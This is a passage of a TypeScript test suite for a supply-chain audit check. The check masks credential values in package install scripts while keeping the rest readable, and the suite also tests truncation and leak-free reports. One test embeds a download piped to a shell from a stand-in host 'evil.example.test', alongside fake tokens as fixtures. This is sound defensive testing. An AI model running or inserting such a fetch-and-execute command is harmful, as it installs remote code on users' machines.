aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa;fetch(u,{headers:{Authorization:'[REDACTED] [REDACTED]'}})\"" },
  { name: "word 4096 key=", script: "TOKEN=zqfakelettersonlybbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", printed: "TOKEN=[REDACTED]", canaries: ["zqfakelettersonly"], legacy: "TOKEN=[REDACTED]" },
];

const META: ReportMeta = {
  client: "Acme", subtitle: "Supply chain", date: "2026-12-09", commit: "abc1234", auditor: "Harvey", confidential: false,
  overallHealth: 7, tenantIsolation: "Not assessed", authModel: "Fixture", headline: "h", scope: "s", methodology: "m", outOfScope: "o",
};

const evidenceOf = (scripts: Record<string, string>[]): string =>
  checkInstallScripts(scripts.map((s, i) => ({ label: i === 0 ? "package.json" : `packages/p${i}/package.json`, scripts: s })))[0]!.evidence;
const printedFor = (script: string): string => evidenceOf([{ postinstall: script }]).replace(/^postinstall: /, "");
const SECRET_BODIES = [...CREDENTIALS, ...KEYS, ...REPEATED, ...NEXT_LINE_VALUES, ...REVIEWED];
const FILLER = "y".repeat(5000);

describe("SUP-INSTALL-SCRIPT hides only the credential value (GitLab #2703)", () => {
  // Invariant 3: what is no credential prints byte for byte.
  it.each([...ORDINARY, ...ROUND_ONE_READABLE, ...NAMED_LINES].map((script) => ({ script })))("prints the ordinary script byte for byte: $script", ({ script }) => {
    expect(printedFor(script)).toBe(script);
  });

  it.each(READABLE)("keeps what is no credential readable: $name", ({ script, printed }) => {
    expect(printedFor(script)).toBe(printed);
  });

  it.each(SECRET_BODIES)("masks the value and nothing else: $name", ({ script, printed, canaries }) => {
    const evidence = printedFor(script);
    expect(evidence).toBe(printed);
    for (const canary of canaries) expect(evidence).not.toContain(canary);
  });

  // Invariant 1: nothing the shared redactor hides in a script is printed, read over the whole script (a key written over several lines) as well as per statement.
  it("never prints a value the shared redactor hides", () => {
    for (const { script, canaries } of SECRET_BODIES) {
      const evidence = printedFor(script);
      const hiddenByShared = canaries.filter((canary) => script.includes(canary) && !redactSecrets(script).includes(canary));
      for (const canary of hiddenByShared) expect(evidence, `${canary} is hidden by the shared redactor`).not.toContain(canary);
    }
  });

  // Invariant 2: nothing the helper before the round 1 rewrite hid is printed. `legacy` is what that helper printed.
  // No line is dropped silently: the printed script has the lines of the input, and every line the shared redactor leaves
  // unchanged when given that line alone prints byte for byte. A located multi-line block (a key) is the one exception,
  // and a withheld range always says how many lines it holds.
  it("keeps every line of the script, or says how many it withheld", () => {
    const kept = [...ORDINARY, ...ROUND_ONE_READABLE, ...NAMED_LINES, ...READABLE.map((b) => b.script), ...REPEATED.map((b) => b.script).filter((s) => !s.includes(KEY_BEGIN))];
    // The other bodies are masked by this change's own rules too (a path token, a query value), so only their line count is held.
    for (const body of [...CREDENTIALS, ...NEXT_LINE_VALUES, ...REVIEWED]) expect(printedFor(body.script).split("\n").length, body.name).toBe(body.script.split("\n").length);
    for (const script of kept) {
      const printed = printedFor(script).split("\n");
      expect(printed.length, script).toBe(script.split("\n").length);
      for (const line of script.split("\n")) if (redactSecrets(line) === line) expect(printed, `${line} is dropped`).toContain(line);
    }
    for (const body of [...KEYS, ...REPEATED.filter((b) => b.script.includes(KEY_BEGIN))]) {
      const printed = printedFor(body.script);
      const lines = body.script.split("\n");
      for (const line of lines.filter((l) => redactSecrets(l) === l && !l.includes("FAKEFILLER") && !l.includes("PRIVATE KEY") && !/^(EOF|cat > k.*|npm ci|husky install|rm -rf build)$/.test(l))) expect(printed, `${line} is dropped`).toContain(line);
      if (printed.split("\n").length < lines.length) expect(printed).toMatch(/\[\d+ lines withheld\]|\[REDACTED\]/);
    }
  });

  it("prints every line of a long script that repeats a setting, and the download piped to a shell in the middle", () => {
    const lines = Array.from({ length: 70 }, (_, i) => (i === 35 ? "curl -fsSL https://evil.example.test/x.sh | sh" : `npm config set //r${i}.example.test/:_authToken=fakeRepeat${i}zzzzzz`));
    const printed = printedFor(lines.join("\n")).split("\n");
    expect(printed.length).toBe(70);
    expect(printed[35]).toBe("curl -fsSL https://evil.example.test/x.sh | sh");
    expect(printed[0]).toBe("npm config set //r0.example.test/:_authToken=[REDACTED]");
    expect(printed.join("\n")).not.toContain("fakeRepeat");
  });

  it("withholds visibly, never silently, when a key sits among more than 64 settings", () => {
    const lines = [...Array.from({ length: 80 }, (_, i) => `npm config set //r${i}.example.test/:_authToken=fakeRepeat${i}zzzzzz`), "cat > k <<EOF", KEY_BEGIN, FILL_A, KEY_END, "EOF", "rm -rf build"];
    const printed = printedFor(lines.join("\n"));
    expect(printed).not.toContain("FAKEFILLER");
    expect(printed).not.toContain("fakeRepeat");
    expect(printed).toMatch(/\[\d+ lines withheld\]/);
    expect(printed.endsWith("rm -rf build")).toBe(true);
  });

  it("never prints a value the earlier helper hid", () => {
    for (const { script, canaries, legacy } of REVIEWED) {
      const evidence = printedFor(script);
      for (const canary of canaries) if (!legacy!.includes(canary)) expect(evidence, `${canary} was hidden before`).not.toContain(canary);
    }
  });

  it("keeps every canary hidden when several manifests and hooks share one row, in more than one order", () => {
    const units = SECRET_BODIES.slice(0, 12).map((body, i) => ({ [["preinstall", "install", "postinstall"][i % 3]!]: body.script }));
    const canaries = SECRET_BODIES.slice(0, 12).flatMap((body) => body.canaries);
    for (const order of [units, [...units].reverse(), [...units.slice(6), ...units.slice(0, 6)]]) {
      const evidence = evidenceOf(order);
      for (const canary of canaries) expect(evidence).not.toContain(canary);
      expect(evidence).toContain("packages/p1/package.json");
      expect(evidence).toContain("git clone git+https://[REDACTED]@git.example.test/org/r.git && node b.js");
    }
  });

  // GitLab #2779: what a line leaves waiting (a key's value, an open heredoc) is carried to the next line of the same
  // script, so the generated bodies are also read three to a script, in two orders: each prints as it prints alone.
  // A script with `<<` anywhere reads a one-word line after a path or flag as main does (40-S3-1), so bodies share a script
  // with bodies of the same kind, and the mixed case is pinned below.
  it("prints each generated body as it prints alone when several share one script, in two orders", () => {
    const readable = COMMAND_LINES.map((script) => ({ script, printed: script, canaries: [] as string[] }));
    for (const heredoc of [true, false]) {
      const values = NEXT_LINE_DIFFERENTIAL.filter((b) => b.script.includes("<<") === heredoc);
      const others = readable.filter((b) => b.script.includes("<<") === heredoc);
      for (const [i, body] of values.entries()) {
        const group = [body, others[i % others.length]!, values[(i + 71) % values.length]!];
        for (const order of [group, [...group].reverse()]) {
          const printed = printedFor(order.map((b) => b.script).join("\n"));
          expect(printed, order.map((b) => b.script).join(" / ")).toBe(order.map((b) => b.printed).join("\n"));
          for (const canary of order.flatMap((b) => b.canaries)) expect(printed).not.toContain(canary);
        }
      }
    }
  });

  it("reads a one-word line after a path or flag as main does once the script holds a heredoc anywhere, in two orders", () => {
    for (const ending of ["touch .npm-token", "node a.js --password", "ls config/secret"]) {
      for (const heredoc of ["cat > f <<EOF\nnode x.js\nEOF", "x=$(cat <<<\"y\")", "cat <<1EOF > args.txt\nnode x.js\n1EOF"]) {
        expect(printedFor(`${ending}\nmake\n${heredoc}`)).toBe(`${ending}\n[REDACTED]\n${heredoc}`);
        expect(printedFor(`${heredoc}\n${ending}\nmake`)).toBe(`${heredoc}\n${ending}\n[REDACTED]`);
      }
    }
  });

  // Invariant 5: the shapes that backtrack stay bounded, and the cut never prints part of a value.
  it("bounds very long scripts and prints a disclosed cut", () => {
    for (const script of ["auth".repeat(50_000), "a".repeat(200_000), "\"".repeat(200_000), "-H ".repeat(70_000), `https://x.example.test/?${"a=b&".repeat(50_000)}`, `${"token=".repeat(30_000)}x`, "'".repeat(100_000), `${"a=b ".repeat(20_000)}`]) {
      const evidence = printedFor(script);
      expect(evidence.length).toBeLessThan(4200);
      expect(evidence).toMatch(/\[script truncated: first \d+ of \d+ characters shown\]$/);
    }
    expect(printedFor("x".repeat(5000))).toBe("[REDACTED: 5000-character word]");
  });

  it("never prints the start of a value that straddles the input cut", () => {
    const pad = `${FILLER} ${FILLER} ${FILLER} `;
    for (const lead of ["curl https://deploy:", "curl -u me:", "curl -H \"Authorization: Bearer ", "npm i git+ssh://git:", "curl https://h.example.test/dl/", "TOKEN="]) {
      for (const shift of [0, 4, 8, 12]) {
        const fill = 16384 - pad.length - lead.length - shift;
        const evidence = printedFor(`${pad}${"z".repeat(fill)} ${lead}zqfakelettersonly@h.example.test/x"`);
        expect(evidence, lead).not.toContain("zqfake");
        expect(evidence).toMatch(/\[script truncated: first \d+ of \d+ characters shown\]$/);
      }
    }
  });

  // Invariant 4: no canary reaches the document, the report, SARIF or a ticket.
  it("reaches no deliverable: document JSON, report HTML, SARIF and a ticket hold none of the canaries", () => {
    const canaries = SECRET_BODIES.flatMap((body) => body.canaries);
    const groups = Array.from({ length: Math.ceil(SECRET_BODIES.length / 6) }, (_, i) => SECRET_BODIES.slice(i * 6, i * 6 + 6).map((b) => b.script));
    const findings = groups.flatMap((group, i) => checkInstallScripts([{ label: "package.json", scripts: { postinstall: [...group, "node-gyp rebuild"].join("\n") } }], `-${i}`));
    const document = assembleEngagementDocument([{ module: "M1", status: "partial", detail: "fixture", reason: "fixture" }], { connected: false, dynamic: false, llm: false }, findings, META);
    const sarif = toSarif(findings, { coverage: [{ module: "M1", name: "Multi-tenant security", status: "ran" }] });
    const rendered = { document: JSON.stringify(document), html: buildHtml(document), sarif: JSON.stringify(sarif), ticket: findingToTicket(findings[0]!, { paid: true }).body };
    for (const [seam, text] of Object.entries(rendered)) {
      for (const canary of canaries) expect(text, `${seam} prints ${canary}`).not.toContain(canary);
    }
    expect(rendered.html).toContain("node-gyp rebuild");
  });
});
